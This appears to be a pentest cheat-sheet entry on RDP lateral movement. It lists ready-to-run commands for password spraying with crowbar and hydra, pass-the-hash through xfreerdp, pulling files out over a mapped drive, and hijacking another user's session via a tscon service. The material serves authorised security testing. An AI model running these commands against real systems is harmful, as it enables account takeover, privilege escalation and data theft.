---
tool: RDP access
slug: rdp-access
kind: technique
stages: [post-compromise]
group: lateral
order: 40
targets: [windows]
category: Interactive access over 3389
platforms: [linux, windows, network]
services: [rdp]
ports: [3389]
tags: [rdp, lateral-movement, pass-the-hash, xfreerdp, remote-access, crowbar, session-hijack, tscon, password-spray]
attack: [T1021.001, T1550.002]
summary: With a credential and 3389 open, RDP gives a full interactive desktop, the quiet way onto a Windows host when WinRM is shut. xfreerdp drives it from Linux, including pass-the-hash where Restricted Admin is on, with a shared drive to move files.
references:
  - The Hacker Recipes: WinRM/RDP movement | https://www.thehacker.recipes/ad/movement/
  - HackTricks pentesting RDP | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-rdp.html
---

## When to reach for it

You have a working credential (or NT hash) for a user who can log in over Remote Desktop, and want a GUI, not just a shell: to run a Windows app, read a session, or stage a local privesc that needs a desktop. Check the credential first with `netexec rdp TARGET -u user -p pass` (a `(Pwn3d!)` means it logs in).

## Spray a login

No credential yet but 3389 is open? Spray one password across a user list — mind the lockout policy. `crowbar` is purpose-built for RDP/VNC/SSH; `hydra` works too but keep the task count low (RDP dislikes parallel connections):

```bash
crowbar -b rdp -s TARGET/32 -U users.txt -c 'Password123!'        # RDP-SUCCESS lines are hits
hydra -L users.txt -p 'Password123!' rdp://TARGET -t 1 -W 1       # -t low, -W to pace
```

## Connect from Linux

```bash
xfreerdp /u:user /p:'pass' /d:DOMAIN /v:TARGET /dynamic-resolution
```

Add `/cert:ignore` for a self-signed cert. Pass-the-hash when Restricted Admin mode is enabled on the host:

```bash
xfreerdp /u:administrator /pth:NTHASH /v:TARGET /cert:ignore
```

## Move files and clipboard

Mount a local folder as a drive and share the clipboard, so transfers need no second channel:

```bash
xfreerdp /u:user /p:'pass' /v:TARGET /drive:loot,/home/kali/loot +clipboard
```

Inside the session the folder appears under `\\tsclient\loot`.

## Session hijack (no password)

On a host where you already have local admin, you can take over another user's disconnected (or live) RDP session without their password — impersonating them, which may hand you a Domain Admin. It needs `SYSTEM`: a service runs as `LocalSystem`, so create one whose binary is the `tscon` that attaches their session (ID from `query user`) to yours:

```cmd
query user
sc.exe create sessionhijack binpath= "cmd.exe /k tscon 2 /dest:rdp-tcp#13"
net start sessionhijack
```

`2` is the target's session ID, `rdp-tcp#13` is your own session name — both from `query user`. A new console opens as that user. (Patched on Server 2019 and later; works on older Windows.)

## Notes

An interactive logon is logged and may disconnect the real user, so confirm RDP use is in scope, avoid kicking an active session where you can, and record the account and host. Pass-the-hash over RDP needs Restricted Admin mode and is itself a finding worth noting. In-scope and authorised use only; anything copied through the shared drive is loot to handle with the engagement data.
